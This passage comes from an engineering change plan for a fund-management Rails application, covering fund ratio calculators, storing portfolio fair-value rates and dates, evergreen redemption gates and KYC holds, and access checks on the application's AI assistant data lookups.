for that fund with `ApplicationController.render` and assert no exception. Features: `fund_ratio.feature`,
`ratio_formula.feature`, `change_tracking_currency.feature`,
`features/funds/reports/{portfolio_report_fund_metrics,portfolio_report_fund_totals,portfolio_report_fund_total_gross_irr,consolidated_portfolio_report,portfolio_report_company_fund_data,portfolio_report_company_fund_lines}.feature`,
`features/core/multiple_portfolio_dashboard.feature`, `features/funds/lp_fund_stats.feature`,
`features/ai/mcp_server/mcp_ontology.feature`, `features/ai/support_assistant/fund_performance_*.feature`.

### FP-G8. Public scopes the calculators sum

| Calculator | Today (inline) | New public method |
|---|---|---|
| `FundPortfolioCalcs#distribution_cents` (:36-37) | `completed.where(payment_date: ..)` two SUMs | `completed_distribution_payments` |
| `#cash_in_hand_cents` :42, `#net_current_assets_cents` :49, `#estimated_carry_cents` :56 | `fund_account_entries.where(name:, reporting_date: ..).order(...).last` | `value_entry(name)` |
| `#collected_cents` :62 | `capital_remittances.verified.where(payment_date: ..)` | `collected_remittances` |
| `#committed_cents` :66 | `capital_commitments` | `committed_commitments` |
| `FundRatioCalcs` XIRR :29, :42 | remittance payments / distribution payments by `payment_date` | `irr_remittance_payments`, `irr_distribution_payments` |
| `FundRatioCalcs` formulas :219-274 (private) | — | public `formula_entries(formula)` |
| `CapitalCommitmentCalcs` :20/:82, :27, :34, :41 | `account_entries.where(name:, cumulative: false, reporting_date: ..).order(...).last` | `value_entry(name)` |
| `CapitalCommitmentCalcs` :48, :53 | verified by `remittance_date`; completed by `payment_date` | `collected_remittances`, `completed_distribution_payments` |
| `InvestorKycCalcs` :47-83, :94, :104 | per-commitment latest; verified; completed | `value_entries(name)`, `collected_remittances`, `completed_distribution_payments` |

| | |
|---|---|
| **Change** | Each sum calls its new method; no `where` changes. `ratio_review` switches from its copies: `ratio_parts.rb:57-59, 89-91, 152-163 (incl. send(:latest_per_commitment)), 198-200, 245-247 (send(:get_ratio_formula_entries)), 272-286`; `changed_since.rb:96, 99-104, 112-116`; `ratio_explanation.rb:397`; `moic_parts.rb:45`; `folio_vs_fund.rb:297`. This also fixes two drifts in the copies: `changed_since.rb:99-102` cuts the **fund** on `remittance_date` (the engine uses `payment_date`), and `:112-116` omits `cumulative: false`. |
| **Migration** | None |
| **Before / after** | No number on any screen changes. The assistant's "records behind paid in" now come from the engine's own scope, so they cannot drift from the ratio. |
| **Could break** | Only `distribution_cents` changes shape (two SUMs → one `pick` of both), integer-exact. Golden dump guards it. |

**Proof:** golden dump of DPI, RVPI, TVPI, PIC, Portfolio Value to Cost for every fund × stored end date on the dev DB
(calculators only, no job, no xirr) before and after: identical. Features: `fund_ratio.feature`, `ratio_formula.feature`,
`change_tracking_currency.feature`, `fund_ratio_run.feature`, `fund_ratio_run_template.feature`,
`features/ai/support_assistant/fund_performance_*.feature`.

### FP-G10 (and G6). `XirrCashflow`

| | |
|---|---|
| **Cause** | `xirr_cashflow.rb:39-41` `def sum; sum(&:amount); end` calls itself (stack overflow). `:27-29` `invalid?` and `:57-61` `invalid_message` call undefined `inflow` / `outflows`; `valid?` (:33-35) calls `invalid?`. |
| **Change** | `def sum = map(&:amount).sum`. Delete `invalid?`, `valid?`, `invalid_message` (no caller in `app/` or `lib/`; the G3 sign check is a new, correctly named method `one_sign?`). `ratio_review` drops its `to_a.sum` workarounds (`input_set.rb:730`, `ratio_explanation.rb:157`, `flow_summary.rb:56`; the comment at `flow_summary.rb:55` calls this "G6", it is G10). |
| **Migration / risk** | None / none (no engine caller). |

**Proof:** `fund_ratio.feature` ("Calculate XIRR from XLS sheets"); the four `fund_performance_*` features.

### FP-G11. Batched MOIC and Portfolio Value to Cost reads

| | |
|---|---|
| **Cause** | `moic_components` calls `pi.as_of` once per **investment** (`fund_ratio_calcs.rb:134-135`), each ~3–5 queries, plus a company load per price lookup. `total_investment_costs_cents` calls `api.as_of` per **holding** (`fund_portfolio_calcs.rb:20-22`, ~8 queries + 2 per sell) and uses only `cost_of_remaining_cents`. Dev Fund 23 (16 holdings): 121 queries (MOIC), 69 (PVC). |
| **Change** | MOIC: port `RatioReview::MoicParts#read` (`moic_parts.rb:41-71`, already batched) into `moic_components`, using `PortfolioInvestment.with_buy_quantities` / `with_net_quantities_on` (`portfolio_computations.rb:38-72`). Keep: per-investment tracking conversion with `.round` (`:194`), today vs past branch (`net_quantity` vs `net_quantity_on`), MOIC's lack of a `conversion_date` filter, the `quantity.positive?` partition, the synthetic-investment path (:151-174), and FMV 0 when no valuation (MOIC is silent where `fmv_on_date` raises). PVC: one grouped conditional SUM per holding of `amount_cents`, `cost_of_sold_cents`, `transfer_amount_cents` over `before(end_date)` (`portfolio_investment_shared.rb:20-23`). |
| **Callers kept correct** | `FundRatioMultiFundCalcs:212,246`, `FundScenarioCalcs:28`, `PortfolioScenarioJob:24,67`. |
| **Migration** | None |
| **Before / after** | Same MOIC and PVC, to the paisa. Fund 23: MOIC ≤ 15 queries, PVC ≤ 5. |

**Proof:** golden dump of MOIC (fund, portfolio company, holding) and PVC for every fund × stored end date, before and
after: identical; query counts printed. Features: `fund_ratio.feature` (MOIC sheet, "Portfolio company MOIC"),
`ratio_formula.feature`, `fund_ratio_run.feature`, `fund_ratio_run_template.feature`, `features/funds/fund_scenarios.feature`,
`features/funds/portfolio/portfolio_scenarios.feature`, `features/funds/portfolio/portfolio_snapshot.feature`.

### FP-P1…P4. Labels on the Ratios screen and the Compute Ratios form (no number changes)

| ID | Label | Where | Text | Markup reference |
|---|---|---|---|---|
| FP-P1 | Which payments IRR vs TVPI count | `FundRatio::RATIO_HELP` (`fund_ratio.rb:61-73`) reaches every tooltip (`_headline_cards.html.erb:17`, `FundRatioDecorator#name` :10-17); plus one note under the Ratios tab header | XIRR: "Every remittance payment by its payment date, verified or not, and every distribution payment by its payment date, completed or not." TVPI/DPI/RVPI (fund): "Paid in = verified remittances' collected amount by payment date; distributions = completed payments (gross − reinvested)." Folio: "Paid in by remittance date." | Note: `fund_ratios/_commitment_empty_state.html.erb` (`alert alert-info py-2 px-3 mb-3`). Mock ③ |
| FP-P2 | LP DPI and TVPI are net | `help_for(name, owner_type:)` (decorator passes `object.owner_type`); the commitment page's two cards (`capital_commitments/_card.html.erb:160`, `_stats_card.html.erb:160`) show the fund's headline ratios, not folio ratios, so they keep the fund wording; the folio wording and the badge appear on the commitment's own Ratios tab grid | "Net of tax, expenses and reinvestment (net payable). The fund's DPI uses gross payable less reinvestment." | Badge `bg-secondary-subtle text-secondary` (the `fund_ratio_decorator.rb:25` badge pattern). Mock ③ |
| FP-P3 | Tracking-currency multiples | `help_for` :98-102 now says "Computed in EUR" for every ratio | For RVPI, DPI, TVPI, Paid In to Committed Capital, Portfolio Value to Cost in tracking currency: "Same as the base-currency figure: these multiples are not converted (only formula entries are)." XIRR (EUR) and MOIC (EUR) keep "Computed in EUR" (they are converted). Grid name gets a muted "same as INR" hint | Same tooltip; muted `small.text-muted`. Mock ③ |
| FP-P4 | Compute Ratios: missing LP value entries | GET branch `funds_controller.rb:296` → ivar; rendered in `funds/_generate_fund_ratios.html.erb` inside `if type == "fund"` next to "Generate For Each Folio" (:24-29), new partial `funds/_ratio_value_entries_notice.html.erb` | "No investor has a **Portfolio FMV** account entry in this fund, so investor RVPI, TVPI and XIRR will count no value from it (unless a ratio formula adds it: only for the ratio the formula is written for). Investor ratios read entries named exactly Portfolio FMV, Cash In Hand and Net Current Assets." + similar names found (`RatioParts#similar_names`, `ratio_parts.rb:187-193`) | `funds/_lp_portfolio_picks_notice.html.erb` (`alert alert-warning d-flex align-items-start gap-2` + `ti ti-alert-triangle`). Mock ④ |

- **FP-P4 check** (fund-wide; no end date is chosen yet at form time): for each of the three names,
  `AccountEntry.where(fund_id:, name:, cumulative: false).where.not(capital_commitment_id: nil).exists?` — three
  `SELECT 1 … LIMIT 1` on existing indexes. No load, no `distinct.pluck` on `account_entries`.
- Example (plan E22 / G7): the dev Demo Fund names its folio value "FMV" → before: folio RVPI 0 with no hint; after: the
  form warns "No investor has a Portfolio FMV entry … Similar names in this fund: FMV".
- Example (plan): Ravi's DPI 0.23x against the fund's 0.25x → the folio DPI tooltip says why (net of the ₹50,000 tax).
- Example (plan G5): Demo Fund TVPI (EUR) = TVPI = 1.379 → tooltip "same as the base-currency figure".

**Could break:** `features/funds/lp_fund_stats.feature:203` asserts "TVPI (USD)" → "Computed in USD"; update it to the
new text. **Proof:** features `lp_fund_stats.feature`, `features/core/validation_rule_engine.feature` (generate form),
`features/funds/date_range_sanity_rules.feature`, `fund_ratio.feature`; screenshot the Ratios tab and form beside the
mocks.

---

## 5. Portfolio

```mermaid
flowchart LR
  V["Valuation dated today<br/>or rate due / edited"] --> J["FairValueDueJob (daily)<br/>PF-G3"]
  B["Recompute fair value<br/>(holding Actions card)"] --> RJ["RecomputeHoldingFairValueJob"]
  E["Existing triggers<br/>valuation save, rate create,<br/>upload, feed, Edit → Save"] --> C
  J --> C["compute_buy_metrics(date)"]
  RJ --> C
  C --> S["per buy: fmv_cents<br/>+ fmv_as_of, fmv_exchange_rate(_id)<br/>+ valuation_id = price used<br/>PF-G1/G2"]
  S --> H["Holding page shows<br/>'as of' and rate"]
  T["TrackingCurrencyJob 00:30<br/>(writes the same 3 fields)"] --> S
```

Running example (from the plan): **Golden Angels Fund I** (INR), **Acme Robotics**. Series B Preferred: 2,000 shares,
$60 (Manual, 30/09/2026), rate 1 USD = ₹84.50 (Manual, 30/11/2026) → FMV ₹1,01,40,000. Series A CCPS: 5,000 at
₹1,800; a Manual ₹2,000 valuation dated **31/12/2026** entered on 01/12/2026. Today 15/12/2026.

### PF-G1 / G2. Store the FMV's rate and date; set `valuation_id` to the price used

| | |
|---|---|
| **Cause (G1)** | `portfolio_computations.rb:111` writes `fmv_cents` from `compute_fmv_cents_on(date)` (:195-201) → `Valuation#per_share_value_in` → `convert_currency` (`with_exchange_rate.rb:17-22`), which keeps the rate only in `@exchange_rate` and assigns `exchange_rate=` only if the record has `exchange_rate_id` — `valuations` has none. So the FMV rate and date are never stored. `portfolio_investments.exchange_rate_id` is the purchase-date cost rate (`portfolio_investment.rb:287-296`). |
| **Cause (G2)** | Step order on create: step 1 `set_valuation` (`portfolio_investment_action.rb:4-7`) picks the **previous** accepted price; step 10 `create_valuation` saves the Cost price but assigns it only `if valuation.blank?` (`portfolio_investment_create.rb:106`); step 12 prices with the **new** Cost row. Later recomputes (sales, rates, valuation saves) never touch `valuation_id`. Dev: 19 of 464 held buys point elsewhere. |
| **Decision: per buy, not on the holding** | The user's item said "on the holding". The holding is a counter_culture roll-up (`portfolio_investment_counters.rb:32-34,58`) with no FMV computation of its own; counter_culture cannot roll up an id or a date; and buys in one holding are legitimately recomputed at different times (a sale recomputes only the lots it used, `attribution_service.rb:59,101`). So the columns go on `portfolio_investments`, written in the same UPDATE as `fmv_cents`. The holding page **derives** its "as of" (min–max over held buys) and its rate (one, or "rates differ"). |
| **Change** | `compute_buy_metrics` (:101-123): resolve the FMV rate once with `FxRateResolver.lookup(entity_id:, from: valuation.currency, to: fund.currency, as_of: date, policy: SourcePolicy.for(fund))` (inside the existing `with_cache`), set `fmv_as_of = date`, `fmv_exchange_rate_id = res&.row_id`, `fmv_exchange_rate = res&.rate` (1 when same currency), `self.valuation = latest_valuation_on(date)`. Do not read the valuation's `@exchange_rate` (it leaks across same-currency calls and `PriceResolver`-cached objects). `compute_sell_metrics` (:135) sets the four to nil. Remove the `valuation.blank?` assignment at `portfolio_investment_create.rb:106` (keep `ctx[:valuation]` for `handle_valuation_errors`); `set_valuation` stays as is (it is overwritten by step 12). `portfolio_investment.rb:5-11`: add the three columns to `AUDIT_EXCLUDED_COMPUTED_COLUMNS` (`valuation_id` already is), so recomputes write no audits. `tracking_currency_job.rb:361-362`: write the same three fields with `fmv_cents` (it calls `pi.compute_fmv` + `update_columns(fmv_cents:)` today, leaving `unrealized_gain_cents`, `instrument_currency_fmv_cents` and `valuation_id` stale — only the three new fields are added here; the existing partial write is reported in §10). |
| **Migration** | Three separate `add_column` on `portfolio_investments` (each INSTANT): `fmv_as_of` date NULL; `fmv_exchange_rate_id` bigint NULL (plain `add_column`, no index, no FK — derived rate rows are updated in place); `fmv_exchange_rate` decimal(20,8) NULL (same precision as `exchange_rates.rate`; needed because derived rows mutate). **Not a large table** per CLAUDE.md (not partitioned; 14 indexes). |
| **Old rows** | NULL → "computed before this change". They fill on the next recompute (PF-G3 job, the button, or any existing trigger). No backfill: the rate used was never recorded. |

**Who reads `valuation_id` (G2 changes their output only where it was wrong):**

| Consumer | file:line | Effect |
|---|---|---|
| Company stats conversion date (`COALESCE(valuations.valuation_date, investment_date)`) | `portfolio_company_stats.rb:57-59` | Cross-currency buys whose pointer was wrong now convert on the right valuation's date |
| Sector / company charts, fund → entity rate date | `aggregate_portfolio_investments_helper.rb:181,241` | Same, when fund currency ≠ entity currency |
| Multi-company stats widget | `_stats_for_multiple_portfolio_companies.html.erb:91` | Same |
| Investment page valuation link | `portfolio_investments/show.html.erb:116` | Links to the price actually used |
| JSON API, MCP `list_portfolio_investments`, grid columns from valuation | `_portfolio_investment.json.jbuilder:50`; `portfolio_assistant_data_manager.rb:279`; `portfolio_investment.rb:169` | Become correct |
| Step "The PI should have a valuation attached" | `features/step_definitions/funds/portfolio.rb:64-67` | Fails for a **future-dated** buy (no price as of today → nil). Check the features that use it; if one uses a future date, assert the valuation of that date instead |

| Who | Before | After |
|---|---|---|
| "Which rate did the Series B use?" | "Implied rate ₹84.50; named only if it equals today's rate" | "1 USD = ₹84.50 (Manual, 30/11/2026), fair value as of 30/11/2026" |
| Holding page, Series B | FMV ₹1,01,40,000 | FMV ₹1,01,40,000 · "as of 30/11/2026 · 1 USD = ₹84.50" (mock ⑤) |
| Investment page valuation link (a held buy pointing at a valuation 3½ months after its recompute) | Wrong valuation | The valuation the FMV used |

| Could break | How it is avoided |
|---|---|
| One extra FX lookup per buy on past-date `as_of` paths (allocation engine `allocate_aggregate_portfolios.rb:34`, as-of report) | Inside the existing `with_cache`; `as_of` records are frozen copies and are not saved. Run `bulk_query_portfolio.feature` (query budgets) |
| Audit explosion | Columns in `AUDIT_EXCLUDED_COMPUTED_COLUMNS` |
| SQLite allocation copy (`portfolio_investment_sqlite.rb`) | Run `allocation_scratch_schema_cache.feature` after migrating |

**Proof:** runner (rolled back): recompute every held buy of 3 dev holdings (one cross-currency): `fmv_cents` identical
to before; new fields set; `valuation_id` equals `PriceResolver` today. Read-only count of held buys whose
`valuation_id` will change. Features: `features/funds/portfolio/{portfolio_investments_and_valuations,aggregate_portfolio_investments,portfolio_gains_and_stock,portfolio_snapshot,bulk_query_portfolio,investment_import,portfolio_imports_and_reports,date_range_sanity_portfolio_investment,portfolio_stats_widget_settings,dashboard_insight_portfolio_widgets}.feature`,
`features/funds/market_data/{fx_rate_sources,market_prices,price_feed,fund_features}.feature`,
`features/funds/ledger/{exchange_rates,tracking_currency_job,change_tracking_currency,allocation_scratch_schema_cache}.feature`,
`features/funds/evergreen/nav_from_portfolio.feature`, `features/core/{multiple_portfolio_dashboard,investor_show_stats}.feature`,
`features/ai/portfolio_assistant/{portfolio_assistant_data_manager,portfolio_assistant}.feature`.

### PF-G3. Daily "fair value due" recompute, and a **Recompute fair value** action

| | |
|---|---|
| **Cause (corrected)** | Existing triggers: a valuation save that is `latest?` (`valuation.rb:106-114` → `Investor#valuation_updated`, synchronous), valuation destroy (`valuations_controller.rb:142-146`), a new non-imported rate (`exchange_rate.rb:21-31`), **rate uploads do recompute** (`import_exchange_rate.rb:67-72`, the plan was wrong), the price feed (`market_data_feed_runner.rb:104-133`), a change of accepted sources (`FundFairValueRecomputeJob`, `fund_enabled.rb:116`), and `TrackingCurrencyJob` (FMV only, tracking entities only). **Not covered:** a valuation dated in the future reaching its date; a rate whose `as_of` is in the future; an **edit** of an existing rate (`ExchangeRate` has only `after_create_commit`, :14); a feed rate updated in place (`market_data_feed_runner.rb:136-145`). |
| **Daily job** | New `FairValueDueJob` (`queue_as :low`), registered in `config/initializers/sidekiq.rb` inside `unless Rails.env.local?` with the per-region local-time pattern (:137-143), at **00:15 local**, before `TrackingCurrencyJob` (00:30, :139). Window = today − 3 … today (idempotent; covers weekends and one missed night; nothing stores a last run). (a) `Valuation.where(valuation_date: window)` (indexed; default scope drops synthetic) → distinct `investment_instrument_id` → held buys (`net_quantity > 0`) → recompute per fund with `find_each_with_buy_quantities` + `FxRateResolver.with_cache` (the `fund_fair_value_recompute_job.rb:14-18` pattern). (b) `ExchangeRate.where.not(source: "derived").where(as_of: window).or(…where(updated_at: window))` → enqueue the existing `ExchangeRatePortfolioInvestmentJob(rate.id)` (it already filters accepting funds). |
| **Action** | `patch :recompute_fair_value, on: :member` (`config/routes/fund.rb:131-134`); `AggregatePortfolioInvestmentsController#recompute_fair_value` (add to `before_action` at :4) enqueues `RecomputeHoldingFairValueJob(holding.id, user.id)` (expensive work in a job) and redirects with "Fair value is being recomputed. The page updates when it is done." `AggregatePortfolioInvestmentPolicy#recompute_fair_value?` = `permissioned_employee?(:update)` (same as `add_valuation?`, :66-68). Hidden on snapshots (the card already is). |
| **Markup reference** | Holding "Actions" card, `aggregate_portfolio_investments/_show.html.erb:184-213`: a `button_to` between **Add Valuation** (:192-198) and **Delete** (:201-209), copying Delete's `data: { action: "click->confirm#popup", turbo: false, msg: }`, class `btn btn-outline-primary`, icon `ti ti-calculator` (as "Recompute Call", `capital_calls/show.html.erb:276-282`). Mock ⑤. |
| **Migration** | None |

| Who | Before | After |
|---|---|---|
| CCPS ₹2,000 dated 31/12/2026 | Still ₹1,800 × 5,000 = ₹90,00,000 in January until someone edits and saves a buy | On 31/12/2026 00:15 the job recomputes: ₹2,000 × 5,000 = ₹1,00,00,000, "as of 31/12/2026" |
| A rate edited in place from ₹84.50 to ₹85.00 | No recompute | Next 00:15: Series B ₹1,02,00,000 |
| Meera, any day | "Edit and Save one of the holding's investments" (plan's workaround) | **Recompute fair value** on the holding |
| Assistant (`why_valuation_not_used`) | Note "Nothing recomputes the holding on that day by itself" | "It becomes the price on 31/12/2026; the nightly recompute applies it, or press Recompute fair value" |

| Could break | How it is avoided |
|---|---|
| Two writers of `fmv_cents` at night | This job runs first (00:15); `TrackingCurrencyJob` writes the same fields (PF-G1) |
| A wide recompute on a busy firm | Only instruments with a valuation in the window, only held buys, `find_each` |
| The synchronous `valuation_updated` path | Unchanged |

**Proof:** runner (rolled back) with a valuation re-dated to today: the job's detection lists exactly that instrument's
held buys; `perform_now` updates FMV and `fmv_as_of`. Features: `features/funds/portfolio/portfolio_investments_and_valuations.feature`
(":81 Delete valuation to recompute PI numbers"), `aggregate_portfolio_investments.feature`, `bulk_query_portfolio.feature`,
`features/funds/market_data/{fx_rate_sources,price_feed,market_prices,fund_features}.feature`,
`features/funds/ledger/{exchange_rates,tracking_currency_job}.feature`. New scenarios: the button (policy-gated, job
enqueued) in `aggregate_portfolio_investments.feature`; the job with a valuation dated today in
`portfolio_investments_and_valuations.feature`.

**Effect on the portfolio plan:** L1 drops "implied" (rate and date are stored for recomputed buys); L2's
`not_recomputed_yet` names the button; G2's implied-price match becomes the fallback for old rows only.

---

## 6. Evergreen

```mermaid
flowchart LR
  O["Pending order"] --> R{"ready_to_deal?"}
  R -->|"journey, money"| X1["(unchanged)"]
  R -->|"journeys off and<br/>KYC not verified<br/>EV-K1"| U["UnreadyRow<br/>'KYC … not verified'<br/>fate: roll if a next date exists;<br/>none: stays if paid, else cancelled"]
  R -->|ready| P["DealingPricer redemption_rows"]
  P --> G["GateAllocator + trace<br/>queue rank, cap, pool, ratio"]
  G --> C["DealingConfirm.store_fills"]
  C --> F["dealing_fills.gate_working<br/>EV-G1"]
  F --> V["Order page fills table:<br/>gate cell tooltip"]
```

Running example (from the plan): **Golden Angels Evergreen Fund**, Class A. 1 Oct 2026 (confirmed): Sunita Menon
(GA-4) redeems 30,000 units, Vikram Shah (GA-5) 10,000, both at ₹1,200; asked ₹4,80,00,000; the gate lets out
₹2,40,00,000, so each is filled 50 %. 1 Jan 2027 (open): Deepa Kapoor (GA-9) subscribes ₹15,00,000; her KYC is no
longer verified.

### EV-G1. Store each redemption's gate working at Confirm

| | |
|---|---|
| **Cause** | `DealingConfirm#store_fills` (`dealing_confirm.rb:91-107`) stores only `requested_units, units, amount_cents, carried_units, early_fee_cents`. `GateAllocator::Fill` (`gate_allocator.rb:19`) has four fields; `apply_investor_caps` (:33-45) drops the cap state; the pool before each order (FIFO, :57-61) and the pro-rata ratio (:52-55) are not kept. The pricer computes the cap inputs (`dealing_pricer.rb:193-205`) and the queue rank (:133) but returns neither. Pool totals are already in `dealing_dates.gate_snapshot`. |
| **Change** | `gate_allocator.rb`: optional `trace:` returning per-order `{queue_rank, pool_key, requested_value_cents, cap: {pct, held_units, filled_units, allowed_value_cents, value_after_cap_cents} or null, pool_before_cents (fifo) or ratio (pro rata), filled_value_cents, limited_by: "investor_cap" \| "pool" \| "none"}`. `Fill` is **not** changed (it is a `Data.define` with callers); `allocate`'s return is unchanged for `EvergreenGateForecast` (`evergreen_gate_forecast.rb:95`). `dealing_pricer.rb`: `investor_caps` also returns held, filled, pct; `RedRow` (:7) gains `gate_working`, filled in `redemption_rows` (:126-139); `hash_key` (:29-34) unchanged. `dealing_confirm.rb:97-99`: pass `gate_working: row.gate_working`; subscriptions nil. |
| **Migration** | `add_column :dealing_fills, :gate_working, :json` — NULL, no default. Not large (one row per order per dealing date). INSTANT. `DealingFill` is not audited. Undo deletes fills, so no cleanup. |
| **Old rows** | NULL → "gate working not stored (confirmed before this change)"; pool totals still come from `gate_snapshot`. |
| **Screen** | Order page fills table (`evergreen/orders/show.html.erb:176-210`, `#order_fills`): the "At the gate" cell gets the working as its tooltip, copying `eg_gate_cells` (`evergreen_orders_helper.rb:73-99`). Mock ⑥. |

| Who | Before | After |
|---|---|---|
| "Why did Sunita get only half on 1 Oct?" | "Asked 30,000, filled 15,000, carried 15,000; the gate's pool was ₹2,40,00,000 of ₹4,80,00,000 asked" — cannot say whether an investor cap cut it | "Queue #1. No investor cap applied. Pro rata: the pool covered 50 % of what was asked, so ₹1,80,00,000 of ₹3,60,00,000. Limited by: the fund's quarterly gate" |
| With an investor gate of 2 % | Cannot say which rule cut it | "Investor cap: 2 % of her holding allowed ₹X; then the pool …; limited by: investor cap" |

| Could break | How it is avoided |
|---|---|
| `Fill` callers | `Fill` unchanged; the working travels alongside |
| Pricing hash ("Pricing changed — review again") | `hash_key` unchanged |

**Proof:** runner (rolled back): confirm a dev dealing date with two gated redemptions; each fill has a working whose
`filled_value_cents` equals `amount_cents`. Features: `features/funds/evergreen/{gates,dealing,dealing_coverage,edge_dealing,review_fixes,regression,settlement,edge_settlement}.feature`
(`gates` and `dealing_coverage` cover the investor gate).

### EV-K1. Hold an order whose KYC is no longer verified

| | |
|---|---|
| **Cause** | `OrderEligibility#check_kyc` (`order_eligibility.rb:63-88`) runs only at placement and, with a folio, checks only that a KYC is **linked** (:67-70). With journeys on, `CheckInvestorKyc` (`check_investor_kyc.rb:17`) re-runs at every pricing but checks "any verified KYC of the investor". With journeys off nothing re-checks, so an order is dealt after its KYC was unverified. |
| **Change** | `DealingOrder#ready_to_deal?` (`dealing_order.rb:103-110`): `return false unless kyc_ready?`. `kyc_ready?` applies when `skip_journey? \|\| workflow_template.nil?` (journeys on keep their own step): the order's KYC is `investor_kyc \|\| capital_commitment&.investor_kyc`; if none (legacy orders), the `CheckInvestorKyc` rule; then `verified`. `DealingPricer#unready_row` (:220-229): a reason branch before money, "Not ready — KYC of Deepa Kapoor is not verified". Preload `:investor_kyc` and `capital_commitment: :investor_kyc` at :52-53. `DealingRoll.fate` (`dealing_roll.rb:67-75`): an order held only for its KYC (it would otherwise have dealt) is `:roll` when there is a next dealing date, even in a fund set to cancel unready orders (decision D-EV1, §11). With **no** next date it follows the fund's existing rule: `:stay` if money was received, else `:cancel` with the KYC reason. A part-filled redemption with no next date is `:close`d as "dealt" on what was filled ("the rest was not carried", HEAD's outcome). A pre-funded order that is also unpaid is not a KYC hold and keeps the fund's non-payment rule. The badge is shown to fund-team users only (`curr_role_employee?`, which works in every view context). `evergreen_badges_helper.rb:95-104` (`eg_order_status_badge`): an amber "KYC not verified" branch so the orders list and order page show the hold before Confirm. |
| **Markup reference** | Dealing-day page unready rows, `evergreen/dealing_dates/show.html.erb:295-300` (subscriptions) and :409-415 (redemptions): `eg_badge(:amber, "alert-triangle", "Not ready") reason — fate`. Mock ⑦. |
| **Migration** | None |
| **"Verified"** | `investor_kycs.verified` (the same column both checks read). Expiry (`expired?`) is not part of it and is not added here. |

| Who | Before | After |
|---|---|---|
| Deepa Kapoor, journeys off, KYC unverified on 10/12 | Dealt on 1 Jan; units allotted | Dealing-day page: "Not ready — KYC of Deepa Kapoor is not verified — will roll to 01 February 2027"; Confirm rolls it; dealt once her KYC is verified again |
| Same, fund set to "cancel unready orders" | Dealt | Rolled, not cancelled (her money and folio stay) |
| Journeys on | Investor-level KYC step | Unchanged |

| Could break | How it is avoided |
|---|---|
| Legacy KYCs flip to unverified on an incidental save (`sync_boolean_fields_from_status`, `investor_kyc.rb:482-494`, when `submission_status` is stale) and their orders start holding | The hold is visible on the dealing-day page and order page before Confirm, with the KYC's name; support re-verifies. A `submission_status` backfill is a separate change (§11 risk) |
| A KYC flip between preview and Confirm | `hash_key` changes → "Pricing changed — review again" (`dealing_confirm.rb:84`), safe |
| Roll emails carry no reason | Mailers are off bounds; the order page shows the reason |

**Proof:** runner (rolled back): a dev open dealing date with one order whose KYC is set unverified in the transaction;
`DealingPricer.preview` lists it unready with the reason and fate `:roll`. Features:
`features/funds/evergreen/{folio_kyc_orders,folio_kyc_link,order_journeys,dealing,orders,notifications,partial_payments,settlement,edge_dealing,review_fixes,regression}.feature`.
New scenario in `folio_kyc_orders.feature`: journeys off, KYC unverified after placing → rolled at Confirm (fund set to
cancel, so the roll override is tested).

**Effect on the evergreen plan:** G1 lets `explain_order_units` name the rule that cut an order; G7 becomes a
`waiting_on_kyc` reason read from the same `UnreadyRow`; E7 changes from "nothing holds it" to the hold.

---

## 7. Security

```mermaid
flowchart TD
  U["User asks"] --> L["Lookups"]
  L -->|"S-2: single records<br/>scope + show?"| R["Tool result"]
  L -->|"S-1b: documents user may open<br/>file_url back (/mcp, in-app)"| R
  R -->|"Support Assistant bridge<br/>drops signed URLs"| M["Model"]
  CC["Code copy<br/>S-3: ops files, guards excluded<br/>jobs list generated"] --> M
  M --> A["Answer"]
  A --> F["Answer filter<br/>S-4: exact names, internal hosts,<br/>server paths, JWT / long hex"]
  F --> OUT["Shown: outside links as text<br/>unless allow-listed"]
  M --> ES["Escalation summary<br/>S-5: secret rule only"]
  M --> TF["Template fix apply<br/>S-6: next turn, before any lookup result"]
```

### S-1b. Restore the download links for documents the user may open

| | |
|---|---|
| **Cause** | Fix 1 (`6140a138b3`) removed the links from every result. Only `download_file_url` was ever in `PortfolioAssistantDataManager#list_documents`; the capital commitment list used `file_url`. |
| **Change** | Put back: `portfolio_assistant_data_manager.rb` `download_file_url: d.file.url` between :472 and :473, `file_url: document.file.url` between :495 and :496; `capital_commitment_assistant_data_manager.rb` `file_url: d.file.url` between :265 and :266, `file_url: document.file.url` between :288 and :289; `ontology/document.yml` `returned_only.download_file_url` after :121 and `get_document.returns.file_url` after :190. The URLs are built inside `visible_documents(...).map` and after the `visible_document` guard (`assistant_document_access.rb:17-41`), so hidden documents stay "not found". |
| **Support Assistant chat** | `McpToolBridge` (used only by the Support Assistant, `fm_cs_chat_provider.rb:281`) removes `file_url` / `download_file_url` from JSON tool results (`SIGNED_URL_KEYS`, deep). Why: production links are S3 presigned (`shrine.rb:19-22`, Shrine `storage/s3.rb:148-152`, 15 minutes) and carry `X-Amz-Credential=ASIA…`, which the secret rule (`support_assistant_secret_scan.rb:12`) matches — every relayed link would become `[removed]` and alert super users (L1). The chat keeps `view_link`, as it does today. |
| **Migration** | None |

| Who | Before (now) | After |
|---|---|---|
| Outside client on `/mcp`, document the user may open | `view_link` only; downloads stopped working | `file_url` / `download_file_url` back, as before fix 1 |
| In-app Portfolio, Portfolio Company and Capital Commitment assistants | `view_link` only | Download link back |
| Neha (user 393), hidden document 4495 | "Document not found" | Unchanged: "Document not found" |
| Support Assistant chat | `view_link` | Unchanged (`view_link`) |

**Proof:** runner (rolled back) as user 393: an allowed document has `file_url`; 4495 reads "not found"; the bridge's
result has no `file_url`. Features: `features/security/mcp_tenant_isolation.feature`,
`features/ai/portfolio_assistant/portfolio_assistant_data_manager.feature`, `features/ai/mcp_server/mcp_ontology.feature`,
`features/security/lp_assistant_document_url.feature`.

### S-2. `show?` on the other data-manager lookups

**Rule (keeps today's screens as the authority):** a lookup of **one record** answers only what that record's show
screen opens (scope + `show?`); a **list** answers what the index screen lists (the scope). Not chosen: `show?` per
list row — for RMs the scope lists capital calls, distributions and remittances (`for_rm`) that `show?` refuses, so
per-row `show?` would make the assistant list less than the index screen does (a behaviour loss the §6 rule forbids).
New shared helper `AssistantRecordAccess` (beside `AssistantDocumentAccess`): `find(user, model, id)` = scope +
`show?`, "not found or no access" otherwise.

| Lookup | file:line | Today | Change | `show?` adds |
|---|---|---|---|---|
| `get_fund_details` | `fund_assistant_data_manager.rb:232` | scope | scope + `show?` | `enable_funds`; RM refused |
| `get_portfolio_company_details` | `portfolio_assistant_data_manager.rb:179` | scope | scope + `show?` | `enable_investors` |
| `get_portfolio_company_snapshot` | `:592` | scope | scope + `show?` | `enable_investors` |
| `get_cap_table` | `:536` + `Investment.where` :541 | Investor scope; **Investment no scope** | company `show?`; `Pundit.policy_scope(user, Investment)` + `InvestmentPolicy#index?` | Investments need an access right + `enable_investments` |
